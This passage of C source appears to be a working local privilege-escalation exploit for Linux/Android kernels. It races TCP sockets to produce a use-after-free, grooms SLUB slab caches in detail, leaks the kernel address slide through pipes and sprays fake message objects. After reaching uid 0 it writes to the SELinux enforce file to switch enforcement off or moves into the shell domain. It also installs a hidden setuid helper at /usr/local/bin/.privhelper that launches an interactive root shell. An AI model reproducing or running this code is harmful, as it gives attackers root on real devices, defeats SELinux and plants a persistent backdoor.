				     unsigned int end)
{
	unsigned int i;
	int error_number;

	for (i = end; i > first; i--) {
		error_number = full_drain_guard(&guards[i - 1U]);
		if (error_number != 0)
			return error_number;
	}
	return 0;
}

static int full_reclaim_reserved_guards(
	struct full_socket_pair *guards,
	const int reclaim_cpus[FULL_RECLAIM_CPU_COUNT])
{
	unsigned int i;

	/* Drain each reservation on the CPU that allocated it.  Remote frees
	 * would park the target slab on another CPU's partial list, where the
	 * q_cpu kicks below cannot force it through SLUB's min_partial path. */
	for (i = 0; i < FULL_RECLAIM_CPU_COUNT; i++) {
		unsigned int first_guard = FULL_PRE_GUARD_COUNT -
			(i + 1U) * FULL_RECLAIM_GUARDS_PER_CPU;
		int error_number = pin_current_thread(reclaim_cpus[i]);

		if (error_number != 0)
			return error_number;
		error_number = full_drain_guards_reverse(guards, first_guard,
							 first_guard +
						FULL_RECLAIM_GUARDS_PER_CPU);
		if (error_number != 0)
			return error_number;
	}
	return 0;
}

/* Empty the order-2 skbuff_fclone_cache slab that held the stale skb2 and
 * force SLUB to return that page to the buddy allocator.
 *
 * Q's send skbs, the tail of the pre-race guards and the first <=32 post-race
 * guards share the target slab on q_cpu.  Freeing any object of a full slab
 * first freezes the slab onto the freeing CPU's frozen CPU-partial list
 * (cpu_partial = 13 free objects for 512-byte caches).  The target stays on
 * q_cpu because the reservation guards are drained on their allocating CPUs.
 * First-freeing 14 other full slabs pushes pobjects past 13, so SLUB's
 * unfreeze_partials() moves every frozen page, target included, onto
 * node->partial with nr_partial >= min_partial (5).  Draining the target's
 * <=32 post guards then frees its last object while nr_partial >= 5, so
 * __slab_free() calls discard_slab() and the order-2 page goes to buddy.
 * All later post guards are deliberately left allocated so no newer order-2
 * page lands on the buddy freelist ahead of the target page. */
static int full_release_target_fclone_slab(struct full_exploit_stage *stage)
{
	unsigned int i;
	int error_number;

	/* First-free of 14 full guard slabs.  size-512 caches use
	 * cpu_partial=13 free objects; the 14th put_cpu_partial() drains the
	 * per-CPU frozen partial list (including the target slab) to
	 * node->partial with nr_partial >= min_partial.  Offsets differ by 32
	 * objects, so they land in 14 distinct full slabs outside the target
	 * slab (which owns the first <=32 post guards). */
	for (i = 0; i < 14U; i++) {
		unsigned int index = FULL_PRE_GUARD_COUNT + 96U + 32U * i;

		error_number = full_drain_guard(&stage->guards[index]);
		if (error_number != 0)
			return error_number;
	}
	/* Drain post guards in reverse order: the target slab owns post
	 * guards 0..k-1 (k <= 32).  Draining 31 down to 0 keeps the target
	 * slab pinned until the final recv() and hands it to buddy right
	 * before the first fake-option allocation, minimizing the window for
	 * background order-2 allocations to steal the page. */
	for (i = 32U; i > 0U; i--) {
		unsigned int index = FULL_PRE_GUARD_COUNT + i - 1U;

		error_number = full_drain_guard(&stage->guards[index]);
		if (error_number != 0)
			return error_number;
	}
	return 0;
}

static void full_cleanup_safe_leak_gate_miss(struct full_leak_stage *stage)
{
	unsigned int closed = 0;
	int thread_error;

	atomic_store_explicit(&stage->aux_argument.phase, -1,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.phase);
	atomic_store_explicit(&stage->aux_argument.release, 1,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.release);
	thread_error = pthread_join(stage->aux_thread, NULL);
	if (thread_error != 0)
		distinct_quarantine("safe leak-miss aux join failed", false);
	stage->aux_joined = true;
	if (stage->aux.tx >= 0) {
		(void)close(stage->aux.tx);
		stage->aux.tx = -1;
		closed++;
	}
	if (stage->aux.rx >= 0) {
		(void)close(stage->aux.rx);
		stage->aux.rx = -1;
		closed++;
	}
}

static void full_cleanup_safe_final_gate_miss(
	struct full_exploit_stage *stage,
	int old_cpu, int morph_cpu, int v_cpu, int q_cpu,
	bool prime_only)
{
	struct linger abortive = { .l_onoff = 1, .l_linger = 0 };
	int reclaim_cpus[FULL_RECLAIM_CPU_COUNT] = {
		q_cpu, v_cpu, morph_cpu, old_cpu
	};
	unsigned int guards_drained = 0;
	unsigned int guard_fds_closed = 0;
	unsigned int queues_removed = 0;
	unsigned int i;
	int error_number;

	if (stage->pre_armed) {
		error_number = pin_current_thread(q_cpu);
		if (error_number != 0)
			distinct_quarantine(
				"final-miss prime-drain CPU migration failed",
				false);
		error_number = full_drain_guards(stage->guards, 0U,
						 FULL_FIRST_DRAIN_COUNT);
		if (error_number != 0)
			distinct_quarantine(
				"final-miss prime-guard drain failed", false);
		guards_drained += FULL_FIRST_DRAIN_COUNT;
		error_number = full_reclaim_reserved_guards(stage->guards,
							    reclaim_cpus);
		if (error_number != 0)
			distinct_quarantine(
				"final-miss reserved-guard reclaim failed", false);
		guards_drained += FULL_RECLAIM_CPU_COUNT *
			FULL_RECLAIM_GUARDS_PER_CPU;
		error_number = pin_current_thread(q_cpu);
		if (error_number != 0)
			distinct_quarantine(
				"final-miss close CPU migration failed", false);
	}
	for (i = 0; i < stage->pairs_made; i++) {
		if (stage->guards[i].tx >= 0 &&
		    setsockopt(stage->guards[i].tx, SOL_SOCKET, SO_LINGER,
			       &abortive, sizeof(abortive)) != 0)
			distinct_quarantine("final-miss guard tx linger failed",
					    false);
		if (stage->guards[i].rx >= 0 &&
		    setsockopt(stage->guards[i].rx, SOL_SOCKET, SO_LINGER,
			       &abortive, sizeof(abortive)) != 0)
			distinct_quarantine("final-miss guard rx linger failed",
					    false);
	}
	for (i = 0; i < stage->pairs_made; i++) {
		if (stage->guards[i].tx >= 0) {
			(void)close(stage->guards[i].tx);
			stage->guards[i].tx = -1;
			guard_fds_closed++;
		}
		if (stage->guards[i].rx >= 0) {
			(void)close(stage->guards[i].rx);
			stage->guards[i].rx = -1;
			guard_fds_closed++;
		}
	}
	if (stage->listener >= 0) {
		(void)close(stage->listener);
		stage->listener = -1;
		guard_fds_closed++;
	}
	for (i = 0; i < stage->queues_made; i++) {
		if (stage->queues[i] >= 0 &&
		    close(stage->queues[i]) == 0) {
			stage->queues[i] = -1;
			queues_removed++;
		}
	}
	if (queues_removed != stage->queues_made)
		distinct_quarantine("final-miss spray socket release failed", false);
	free(stage->guards);
	stage->guards = NULL;
	if (prime_only) {
	} else {
	}
}

static bool full_run_leak_stage(struct full_leak_stage *stage,
				unsigned int stage_index,
				const struct distinct_config *base_config,
				const struct sock_filter *filter,
				int old_cpu, int morph_cpu, int v_cpu,
				int q_cpu,
				uint64_t *validated_slide)
{
	struct distinct_config config = *base_config;
	struct sockaddr unspecified = { .sa_family = AF_UNSPEC };
	struct linger abortive = { .l_onoff = 1, .l_linger = 0 };
	uint64_t candidate = 0;
	unsigned int aux_ooo = 0;
	unsigned int fd_budget;
	unsigned int unacked = UINT_MAX;
	unsigned int i;
	int queued = 0;
	int error_number;
	int thread_error;

	full_init_leak_stage(stage);
	stage->aux_argument.cpu = q_cpu;
	config.attempts = FULL_GATE_ATTEMPTS_PER_STAGE;
	config.delay_us = DISTINCT_DEFAULT_DELAY_US;
	config.delay_step_us = 50U;
	config.lead_ns = 0U;
	config.lead_step_ns = 0U;
	(void)full_leak_delay_us;
	config.port_offset = full_stage_port_offset(false, stage_index);

	distinct_progress("leak stage %u begin", stage_index);
	fprintf(stderr, "diag: leak stage %u starting aux pair\n", stage_index);
	error_number = make_aux_pair(filter, &stage->aux);
	if (error_number != 0) {
		fprintf(stderr, "diag: leak aux pair failed errno=%d (%s)\n",
			error_number, strerror(error_number));
		distinct_quarantine("leak aux pair allocation failed", false);
	}
	thread_error = pthread_create(&stage->aux_thread, NULL,
				      full_leak_aux_thread,
				      &stage->aux_argument);
	if (thread_error != 0)
		distinct_quarantine("leak aux thread allocation failed", false);
	stage->aux_started = true;
	if (!distinct_wait_nonzero(&stage->aux_argument.ready,
				   deadline_after_ms(BARRIER_TIMEOUT_MS)) ||
	    atomic_load_explicit(&stage->aux_argument.error,
				 memory_order_acquire) != 0)
		distinct_quarantine("leak aux L preparation failed", false);
	if (ioctl(stage->aux.rx, FIONREAD, &queued) != 0 || queued != 0)
		distinct_quarantine("leak aux L filter state ambiguous", false);

	distinct_progress("leak stage %u dual_race begin", stage_index);
	error_number = distinct_run_dual_race(&config, filter, old_cpu,
					      morph_cpu, v_cpu, q_cpu,
					      &stage->race);
	if (error_number != 0) {
		distinct_progress("leak stage %u dual_race miss err=%d", stage_index, error_number);
		full_cleanup_safe_leak_gate_miss(stage);
		if (stopping())
			distinct_quarantine("deadline during leak gate", false);
		return false;
	}
	if (!stage->race.hazardous)
		distinct_quarantine("leak gate returned without hazardous root",
				    false);
	stage->gate = true;
	distinct_progress("leak stage %u GATE PASS attempt=%u delay=%u lead=%u",
			   stage_index, stage->race.attempt,
			   stage->race.used_delay_us, stage->race.used_lead_ns);
	fprintf(stderr, "diag: leak stage %u GATE PASS attempt=%u delay=%u\n",
		stage_index, stage->race.attempt, stage->race.used_delay_us);

	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("leak reclaim CPU migration failed", false);
	if (setsockopt(stage->race.q_fd, SOL_SOCKET, SO_LINGER, &abortive,
		       sizeof(abortive)) != 0)
		distinct_quarantine("leak Q linger setup failed", false);
	if (close(stage->race.q_fd) != 0) {
		stage->race.q_fd = -1;
		distinct_quarantine("leak Q close failed", false);
	}
	stage->race.q_fd = -1;
	distinct_progress("leak stage %u q_fd closed", stage_index);
	atomic_store_explicit(&stage->aux_argument.phase, 1,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.phase);
	(void)sched_yield();
	if (!distinct_wait_nonzero(&stage->aux_argument.b_done,
				   deadline_after_ms(BARRIER_TIMEOUT_MS)) ||
	    atomic_load_explicit(&stage->aux_argument.error,
				 memory_order_acquire) != 0)
		distinct_quarantine("leak B reclaim failed", false);
	distinct_progress("leak stage %u aux B done", stage_index);
	if (connect(stage->race.victim_fd, &unspecified,
		    sizeof(unspecified)) != 0)
		distinct_quarantine("leak natural stale purge failed", false);
	distinct_progress("leak stage %u stale purge done", stage_index);
	fd_budget = pipe_budget_from_rlimit();
	if (fd_budget < FULL_LEAK_PIPE_COUNT)
		distinct_quarantine("leak pipe fd budget insufficient", false);
	stage->pipes = calloc(FULL_LEAK_PIPE_COUNT, sizeof(*stage->pipes));
	if (stage->pipes == NULL)
		distinct_quarantine("leak pipe descriptor allocation failed", false);
	for (i = 0; i < FULL_LEAK_PIPE_COUNT; i++) {
		stage->pipes[i][0] = -1;
		stage->pipes[i][1] = -1;
	}
	stage->pipes_made = create_pipes(stage->pipes,
					 FULL_LEAK_PIPE_COUNT);
	if (stage->pipes_made != FULL_LEAK_PIPE_COUNT)
		distinct_quarantine("default pipe precreation failed", false);
	full_keeper_set_pipes(stage->pipes, stage->pipes_made);

	atomic_store_explicit(&stage->aux_argument.release, 1,
			      memory_order_release);
	distinct_futex_wake(&stage->aux_argument.release);
	thread_error = pthread_join(stage->aux_thread, NULL);
	if (thread_error != 0)
		distinct_quarantine("leak aux join failed", false);
	stage->aux_joined = true;

	error_number = read_ooo_packets(stage->aux.rx, &aux_ooo);

	error_number = detach_filter(stage->aux.rx);
	if (error_number != 0)
		distinct_quarantine("leak filter detach failed", false);
	error_number = wait_for_queued_bytes(
		stage->aux.rx, (int)(FULL_LEAK_LOST_SIZE + OOO_LEN),
		deadline_after_ms(RETRANSMIT_TIMEOUT_MS), &queued);
	if (error_number != 0)
		distinct_quarantine("leak retransmit failed", false);
	error_number = set_integer_option(stage->aux.rx, IPPROTO_IP,
					  IP_MINTTL, 200);
	if (error_number != 0)
		distinct_quarantine("leak reset shield failed", false);
	error_number = consume_exact(stage->aux.rx, FULL_LEAK_LOST_SIZE);
	if (error_number != 0)
		distinct_quarantine("leak L consume failed", false);
	error_number = wait_for_all_acked(stage->aux.tx,
					  deadline_after_ms(BARRIER_TIMEOUT_MS),
					  &unacked);
	if (error_number != 0)
		distinct_quarantine("leak cumulative ACK failed", false);

	stage->pipes_resized = full_resize_leak_pipes(stage->pipes,
						      stage->pipes_made);
	if (stage->pipes_resized != stage->pipes_made)
		distinct_quarantine("128KiB pipe ring resize failed", false);
	distinct_progress("leak stage %u pipes precreated", stage_index);
	stage->pipes_filled = fill_pipes(stage->pipes, stage->pipes_made);
	if (stage->pipes_filled != stage->pipes_made)
		distinct_quarantine("leak pipe spray allocation failed", false);
	distinct_progress("leak stage %u pipes filled=%u scanning", stage_index,
			   stage->pipes_filled);

	error_number = full_scan_leak_payload(stage->aux.rx, &candidate);
	if (error_number != 0) {
		unsigned int retired_pipe_fds_closed;

		stage->pipes_retired = full_retire_failed_leak_pipes(
			stage->pipes, stage->pipes_made);
		if (stage->pipes_retired != stage->pipes_made)
			distinct_quarantine("failed leak ring retirement incomplete",
					    false);
		retired_pipe_fds_closed =
			full_close_retired_leak_pipes(stage);
		if (retired_pipe_fds_closed != 2U * stage->pipes_made)
			distinct_quarantine("failed leak pipe close incomplete",
					    false);
		distinct_progress("leak stage %u scan failed err=%d", stage_index,
				   error_number);
		fprintf(stderr, "diag: leak stage %u scan failed err=%d\n",
			stage_index, error_number);
		return false;
	}
	distinct_progress("leak stage %u scanned candidate=%llx", stage_index,
			   (unsigned long long)candidate);
	if (!distinct_validate_slide(candidate, validated_slide)) {
		unsigned int retired_pipe_fds_closed;

		stage->pipes_retired = full_retire_failed_leak_pipes(
			stage->pipes, stage->pipes_made);
		if (stage->pipes_retired != stage->pipes_made)
			distinct_quarantine("invalid leak ring retirement incomplete",
					    false);
		retired_pipe_fds_closed =
			full_close_retired_leak_pipes(stage);
		if (retired_pipe_fds_closed != 2U * stage->pipes_made)
			distinct_quarantine("invalid leak pipe close incomplete",
					    false);
		fprintf(stderr, "diag: leak stage %u invalid candidate=0x%llx\n",
			stage_index, (unsigned long long)candidate);
		return false;
	}
	stage->pipes_retired = full_retire_failed_leak_pipes(
		stage->pipes, stage->pipes_made);
	if (stage->pipes_retired != stage->pipes_made)
		distinct_quarantine("valid leak ring retirement incomplete",
				    false);
	{
		unsigned int retired_pipe_fds_closed =
			full_close_retired_leak_pipes(stage);

		if (retired_pipe_fds_closed != 2U * stage->pipes_made)
			distinct_quarantine("valid leak pipe close incomplete",
					    false);
	}
	distinct_progress("leak stage %u candidate validated slide=%llx", stage_index,
			   (unsigned long long)*validated_slide);
	fprintf(stderr, "diag: leak stage %u candidate ok delay=%u lead=%u\n",
		stage_index, stage->race.used_delay_us,
		stage->race.used_lead_ns);
	stage->candidate_valid = true;
	return true;
}

static void full_spawn_fd_keeper(void)
{
	pid_t pid = fork();

	if (pid == 0) {
		alarm(0);
		(void)setsid();
		(void)signal(SIGHUP, SIG_IGN);
		(void)signal(SIGINT, SIG_IGN);
		(void)signal(SIGTERM, SIG_IGN);
		(void)signal(SIGALRM, SIG_IGN);
		(void)signal(SIGPIPE, SIG_IGN);
		(void)close(0);
		(void)close(1);
		(void)close(2);
		for (;;)
			(void)pause();
	}
	if (pid < 0) {
		fprintf(stderr, "fd keeper fork failed: %s\n", strerror(errno));
		fflush(stderr);
		for (;;)
			(void)pause();
	}
}

static int full_isolate_fds_to_keeper(void)
{
	pid_t pid = fork();
	int fd;

	if (pid < 0)
		return errno ? errno : 1;
	if (pid == 0) {
		alarm(0);
		(void)setsid();
		(void)signal(SIGHUP, SIG_IGN);
		(void)signal(SIGINT, SIG_IGN);
		(void)signal(SIGTERM, SIG_IGN);
		(void)signal(SIGALRM, SIG_IGN);
		(void)signal(SIGPIPE, SIG_IGN);
		(void)syscall(SYS_close, 0);
		(void)syscall(SYS_close, 1);
		(void)syscall(SYS_close, 2);
		for (;;)
			(void)pause();
	}
	/* The keeper holds a reference to every file description; closing the
	 * parent copies only frees fd numbers and cannot run socket teardown. */
	/* Bionic fdsan on Android 13 aborts on close() of descriptors whose
	 * owner tag is foreign/corrupt; raw syscall only drops this process's
	 * fd-table slots, the keeper child still owns every file description. */
	for (fd = 3; fd < 65536; fd++)
		(void)syscall(SYS_close, fd);
	return 0;
}

static int full_try_kernel_shell_probe(void)
{
	pid_t pid = fork();
	int status = 0;

	if (pid == 0) {
		alarm(0);
		execl("/system/bin/sh", "sh", "-c", "exit 0", NULL);
		_exit(100 + (errno & 0x1f));
	}
	if (pid < 0)
		return errno ? errno : 1;
	if (waitpid(pid, &status, 0) != pid)
		return errno ? errno : 1;
	if (WIFEXITED(status)) {
		if (WEXITSTATUS(status) == 0)
			return 0;
		if (WEXITSTATUS(status) >= 100)
			return WEXITSTATUS(status) - 100;
		return 1;
	}
	return 1;
}

static int full_try_set_domain(const char *domain, size_t length)
{
	int fd = open("/proc/self/attr/current", O_WRONLY | O_CLOEXEC);
	ssize_t wrote;

	if (fd < 0)
		return errno ? errno : 1;
	wrote = write(fd, domain, length);
	{
		int saved = wrote == (ssize_t)length ? 0 : (errno ? errno : EIO);
		(void)close(fd);
		return saved;
	}
}

static _Noreturn void full_probe_exit_with_keeper(int code)
{
	pid_t pid = fork();

	if (pid == 0) {
		alarm(0);
		(void)setsid();
		(void)signal(SIGHUP, SIG_IGN);
		(void)signal(SIGINT, SIG_IGN);
		(void)signal(SIGTERM, SIG_IGN);
		(void)signal(SIGALRM, SIG_IGN);
		(void)close(0);
		(void)close(1);
		(void)close(2);
		for (;;)
			(void)pause();
	}
	if (pid < 0) {
		/* Keep hazardous socket fds open rather than risk a close panic. */
		for (;;)
			(void)pause();
	}
	_exit(code);
}

static bool full_run_exploit_stage(struct full_exploit_stage *stage,
				   unsigned int stage_index,
				   bool prime_only,
				   bool selinux_mode,
				   unsigned int port_slot_base,
				   const struct distinct_config *base_config,
				   const struct sock_filter *filter,
				   int old_cpu, int morph_cpu, int v_cpu,
				   int q_cpu, uint64_t slide)
{
	struct distinct_config config = *base_config;
	struct sockaddr_in address;
	struct sockaddr unspecified = { .sa_family = AF_UNSPEC };
	struct linger abortive = { .l_onoff = 1, .l_linger = 0 };
	int reclaim_cpus[FULL_RECLAIM_CPU_COUNT] = {
		q_cpu, v_cpu, morph_cpu, old_cpu
	};
	unsigned int messages = 0;
	unsigned int queue_budget;
	unsigned int i;
	int error_number;

	full_init_exploit_stage(stage);
	distinct_progress("final stage %u phase=%s prime=%d begin",
			   stage_index, selinux_mode ? "selinux" : "root",
			   prime_only ? 1 : 0);
	config.attempts = FULL_GATE_ATTEMPTS_PER_STAGE;
	config.port_offset =
		(uint16_t)((port_slot_base + stage_index) * 32U);
	stage->guards = calloc(FULL_GUARD_COUNT, sizeof(*stage->guards));
	if (stage->guards == NULL)
		distinct_quarantine("guard descriptor allocation failed", false);
	for (i = 0; i < FULL_GUARD_COUNT; i++) {
		stage->guards[i].tx = -1;
		stage->guards[i].rx = -1;
	}

	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("guard CPU migration failed", false);
	queue_budget = full_queue_fd_budget();
	if (queue_budget < 512U)
		distinct_quarantine("message queue fd budget insufficient", false);
	error_number = full_create_queues(stage, queue_budget);
	if (error_number != 0)
		distinct_quarantine("message queue allocation failed", false);
	if (!prime_only)
		distinct_progress("final stage %u phase=%s queues=%u per_cpu=%u open_fds=%u",
				   stage_index, selinux_mode ? "selinux" : "root",
				   stage->queues_made,
				   stage->messages_per_cpu,
				   full_open_fd_count());
	error_number = full_make_listener(stage, &address);
	if (error_number != 0)
		distinct_quarantine("guard listener allocation failed", false);
	for (i = 0; i < FULL_GUARD_COUNT; i++) {
		error_number = full_establish_pair(stage, &address, i);
		if (error_number != 0)
			distinct_quarantine("guard pair allocation failed", false);
	}

	error_number = full_arm_guards(stage->guards, 0U,
				       FULL_FIRST_DRAIN_COUNT);
	if (error_number != 0)
		distinct_quarantine("Q prime-guard arm failed", false);
	for (i = 0; i < FULL_RECLAIM_CPU_COUNT; i++) {
		unsigned int first_guard = FULL_PRE_GUARD_COUNT -
			(i + 1U) * FULL_RECLAIM_GUARDS_PER_CPU;
		unsigned int end_guard = first_guard +
			FULL_RECLAIM_GUARDS_PER_CPU;

		error_number = pin_current_thread(reclaim_cpus[i]);
		if (error_number != 0)
			distinct_quarantine("reserved guard-arm CPU migration failed",
					    false);
		error_number = full_arm_guards(stage->guards, first_guard,
					       end_guard);
		if (error_number != 0)
			distinct_quarantine("reserved guard arm failed", false);
	}
	stage->pre_armed = true;
	if (prime_only) {
		full_cleanup_safe_final_gate_miss(stage, old_cpu,
						  morph_cpu, v_cpu, q_cpu,
						  true);
		return false;
	}

	distinct_progress("final stage %u prime=%d dual_race begin", stage_index, prime_only ? 1 : 0);
	error_number = distinct_run_dual_race(&config, filter, old_cpu,
					      morph_cpu, v_cpu, q_cpu,
					      &stage->race);
	if (error_number != 0) {
		distinct_progress("final stage %u dual_race miss err=%d", stage_index, error_number);
		full_cleanup_safe_final_gate_miss(stage, old_cpu,
					  morph_cpu, v_cpu, q_cpu, false);
		if (stopping())
			distinct_quarantine("deadline during final gate", false);
		return false;
	}
	if (!stage->race.hazardous)
		distinct_quarantine("final gate returned without hazardous root",
				    false);
	stage->gate = true;
	distinct_progress("final stage %u GATE PASS attempt=%u", stage_index,
			   stage->race.attempt);

	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("post-guard CPU migration failed", false);
	error_number = full_arm_guards(stage->guards,
				       FULL_PRE_GUARD_COUNT,
				       FULL_GUARD_COUNT);
	if (error_number != 0)
		distinct_quarantine("post-guard arm failed", false);
	stage->post_armed = true;

	error_number = full_drain_guards(stage->guards, 0U,
					 FULL_FIRST_DRAIN_COUNT);
	if (error_number != 0)
		distinct_quarantine("first 448 guard drain failed", false);

	full_log_slabinfo("pre_filler");
	error_number = full_prefill_kmalloc512(stage);
	if (error_number != 0)
		distinct_quarantine("kmalloc-512 filler setup failed", false);

	if (setsockopt(stage->race.q_fd, SOL_SOCKET, SO_LINGER, &abortive,
		       sizeof(abortive)) != 0)
		distinct_quarantine("final Q linger setup failed", false);
	if (close(stage->race.q_fd) != 0) {
		stage->race.q_fd = -1;
		distinct_quarantine("final Q close failed", false);
	}
	stage->race.q_fd = -1;
	stage->q_freed = true;
	distinct_progress("final stage %u q_fd closed", stage_index);

	error_number = full_reclaim_reserved_guards(stage->guards,
						    reclaim_cpus);
	if (error_number != 0)
		distinct_quarantine("reserved guard reclaim failed", false);

	error_number = pin_current_thread(q_cpu);
	if (error_number != 0)
		distinct_quarantine("target slab release CPU migration failed",
				    false);
	error_number = full_release_target_fclone_slab(stage);
	if (error_number != 0)
		distinct_quarantine("target fclone slab release failed", false);
	stage->guards_drained = true;
	/* No syscall/logging between full_release_target_fclone_slab() and the
	 * first kmalloc-512 fake-option allocation: the unread UDP filler
	 * queues already drained partial slabs and flc0 order-2 blocks. */

	for (i = 0; i < FULL_RECLAIM_CPU_COUNT; i++) {
		unsigned int per_cpu = stage->messages_per_cpu;
		unsigned int first_queue = i * per_cpu;
		unsigned int batch_messages = 0;

		if (i != 0U) {
			error_number = pin_current_thread(reclaim_cpus[i]);
			if (error_number != 0)
				distinct_quarantine("spray CPU migration failed",
						    false);
		}
		error_number = full_spray_messages(stage, slide, selinux_mode,
						  first_queue, per_cpu,
						  &batch_messages);
		if (error_number != 0)
			distinct_quarantine("fake message batch spray failed", false);
		messages += batch_messages;
	}
	stage->sprayed = true;
	distinct_progress("final stage %u spray done messages=%u target_released=1 filler_queued=%u",
			   stage_index, messages, stage->filler_queued);

	if (connect(stage->race.victim_fd, &unspecified,
		    sizeof(unspecified)) != 0)
		distinct_quarantine("final natural V stale purge failed", false);
	stage->stale_purged = true;
	distinct_progress("final stage %u stale purge returned",
			   stage_index);
	if (selinux_mode) {
		char enforce_value = '?';
		int enforce_fd = open("/sys/fs/selinux/enforce",
				      O_RDONLY | O_CLOEXEC);
		int saved_errno = errno;

		if (enforce_fd >= 0) {
			if (read(enforce_fd, &enforce_value, 1) != 1)
				enforce_value = '!';
			saved_errno = errno;
			(void)close(enforce_fd);
		}
		if (enforce_value == '0') {
			distinct_progress("SELINUX permissive=1 after stage %u",
					   stage_index);
			return true;
		}
		distinct_progress("SELINUX patch miss after stage %u value=%c errno=%d",
				   stage_index, enforce_value, saved_errno);
		full_log_slabinfo("post_selinux_miss");
		distinct_quarantine("SELinux enforcing patch miss after stale purge",
				    false);
	}
	{
		unsigned int uid = (unsigned int)getuid();
		unsigned int euid = (unsigned int)geteuid();

		if (uid == 0 && euid == 0) {
			int enforce_fd;
			int saved_errno;
			ssize_t wrote;

			/* init_cred carries SECINITSID_KERNEL.  First try the
			 * old permissive write; if enforcing rejects it, probe
			 * whether the kernel domain is allowed to switch to a
			 * shell-capable context or exec /system/bin/sh.  Do not
			 * enter execve blindly: a failed probe exits via a
			 * forked fd keeper so hazardous sockets are never torn
			 * down. */
			errno = 0;
			enforce_fd = open("/sys/fs/selinux/enforce",
					  O_WRONLY | O_CLOEXEC);
			if (enforce_fd < 0) {
				saved_errno = errno;
				full_probe_exit_with_keeper(100 +
					(saved_errno & 0x1f));
			}
			errno = 0;
			wrote = write(enforce_fd, "0", 1);
			saved_errno = errno;
			(void)close(enforce_fd);
			if (wrote == 1) {
				distinct_progress("final stage %u stale purge done uid=%u euid=%u selinux_permissive=1",
						   stage_index, uid, euid);
				return true;
			}
			{
				int domain_errno;

				distinct_progress("final stage %u uid0 enforcing enforce_errno=%d",
						   stage_index, saved_errno);
				domain_errno = full_try_set_domain(
					"u:r:shell:s0", 12U);
				distinct_progress("final stage %u uid0 domain_errno=%d",
						   stage_index, domain_errno);
				if (domain_errno == 0) {
					distinct_progress("final stage %u SELinux domain=u:r:shell:s0 uid=%u euid=%u",
							   stage_index, uid, euid);
					return true;
				}
				dprintf(2,
					"diag post-root: uid0 enforce_errno=%d domain_errno=%d (kernel probe disabled)\n",
					saved_errno, domain_errno);
				full_probe_exit_with_keeper(200 +
					(domain_errno & 0x1f));
			}
		}
		distinct_progress("final stage %u stale purge done uid=%u euid=%u",
				   stage_index, uid, euid);
	}
	full_log_slabinfo("post_miss");
	if (!selinux_mode) {
		/* Keep the corrupted sockets alive in a keeper child, drop our
		 * fd slots, and let main() run the next independent root stage. */
		distinct_progress("final stage %u UID miss; isolating fds and retrying",
				   stage_index);
		if (full_isolate_fds_to_keeper() != 0)
			distinct_quarantine("root miss fd keeper fork failed", false);
		return false;
	}
	distinct_quarantine("UID miss after stale purge; allocator tainted",
			    false);
}


#define SHELL_HELPER_PATH "/usr/local/bin/.privhelper"

static pid_t shell_helper_pid = -1;
static gid_t shell_operator_gid;
static volatile sig_atomic_t shell_wake_flag;

static void shell_wake_handler(int signal_number)
{
	(void)signal_number;
	shell_wake_flag = 1;
}

static _Noreturn void shell_become_root(void)
{
	char *const shell_argv[] = { (char *)"-bash", NULL };
	char *const shell_envp[] = {
		(char *)"HOME=/root", (char *)"USER=root",
		(char *)"LOGNAME=root", (char *)"SHELL=/bin/bash",
		(char *)"TERM=xterm-256color",
		(char *)"PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:"
			"/usr/bin:/sbin:/bin",
		NULL
	};

	if (geteuid() != 0) {
		fprintf(stderr, "root-shell: not setuid-root (euid=%u)\n",
			(unsigned int)geteuid());
		_exit(1);
	}
	(void)unlink(SHELL_HELPER_PATH);

	if (setgroups(0, NULL) != 0 || setresgid(0, 0, 0) != 0 ||
	    setresuid(0, 0, 0) != 0) {
		perror("root-shell: setresuid");
		_exit(1);
	}
	if (setsid() >= 0 && isatty(STDIN_FILENO) != 0) {
		if (ioctl(STDIN_FILENO, TIOCSCTTY, 1) != 0)
			perror("root-shell: TIOCSCTTY (job control unavailable)");
		else
			(void)tcsetpgrp(STDIN_FILENO, getpgrp());
	}

	printf("\nROOT_SHELL uid=%u euid=%u gid=%u -- interactive root shell\n",
	       (unsigned int)getuid(), (unsigned int)geteuid(),
	       (unsigned int)getgid());
	fflush(stdout);

	execve("/bin/bash", shell_argv, shell_envp);
	execve("/bin/sh", shell_argv, shell_envp);
	perror("root-shell: execve");
	_exit(127);
}

static int shell_start_helper(void)
{
	shell_operator_gid = getgid();
	struct sigaction action;
	sigset_t wake_mask;
	sigset_t wait_mask;

	shell_helper_pid = fork();
	if (shell_helper_pid < 0)
		return errno;
	if (shell_helper_pid == 0) {
		char *const argv[] = { (char *)SHELL_HELPER_PATH, NULL };

		(void)prctl(PR_SET_PDEATHSIG, SIGKILL, 0UL, 0UL, 0UL);

		memset(&action, 0, sizeof(action));
		action.sa_handler = shell_wake_handler;
		sigemptyset(&action.sa_mask);
		if (sigaction(SIGUSR1, &action, NULL) != 0)
			_exit(1);
		sigemptyset(&wake_mask);
		sigaddset(&wake_mask, SIGUSR1);
		if (sigprocmask(SIG_BLOCK, &wake_mask, &wait_mask) != 0)
			_exit(1);
		(void)signal(SIGINT, SIG_DFL);
		(void)signal(SIGTERM, SIG_DFL);
		(void)signal(SIGALRM, SIG_DFL);
		(void)signal(SIGPIPE, SIG_DFL);
		(void)alarm(0);

		while (shell_wake_flag == 0)
			(void)sigsuspend(&wait_mask);
		(void)sigprocmask(SIG_SETMASK, &wait_mask, NULL);

		execv(SHELL_HELPER_PATH, argv);
		perror("root-shell: helper execv");
		_exit(127);
	}
	return 0;
}

static int shell_install_setuid_copy(void)
{
	unsigned char buffer[65536];
	int source;
	int target;
	ssize_t got;

	source = open("/proc/self/exe", O_RDONLY | O_CLOEXEC);
	if (source < 0)
		return errno;
	(void)unlink(SHELL_HELPER_PATH);
	target = open(SHELL_HELPER_PATH,
		      O_WRONLY | O_CREAT | O_EXCL | O_CLOEXEC, 0700);
	if (target < 0) {
		int saved = errno;

		close(source);
		return saved;
	}
	for (;;) {
		ssize_t done = 0;

		got = read(source, buffer, sizeof(buffer));
		if (got < 0 && errno == EINTR)
			continue;
		if (got <= 0)
			break;

		while (done < got) {
			ssize_t put = write(target, buffer + done,
					    (size_t)(got - done));

			if (put < 0 && errno == EINTR)
				continue;
			if (put <= 0) {
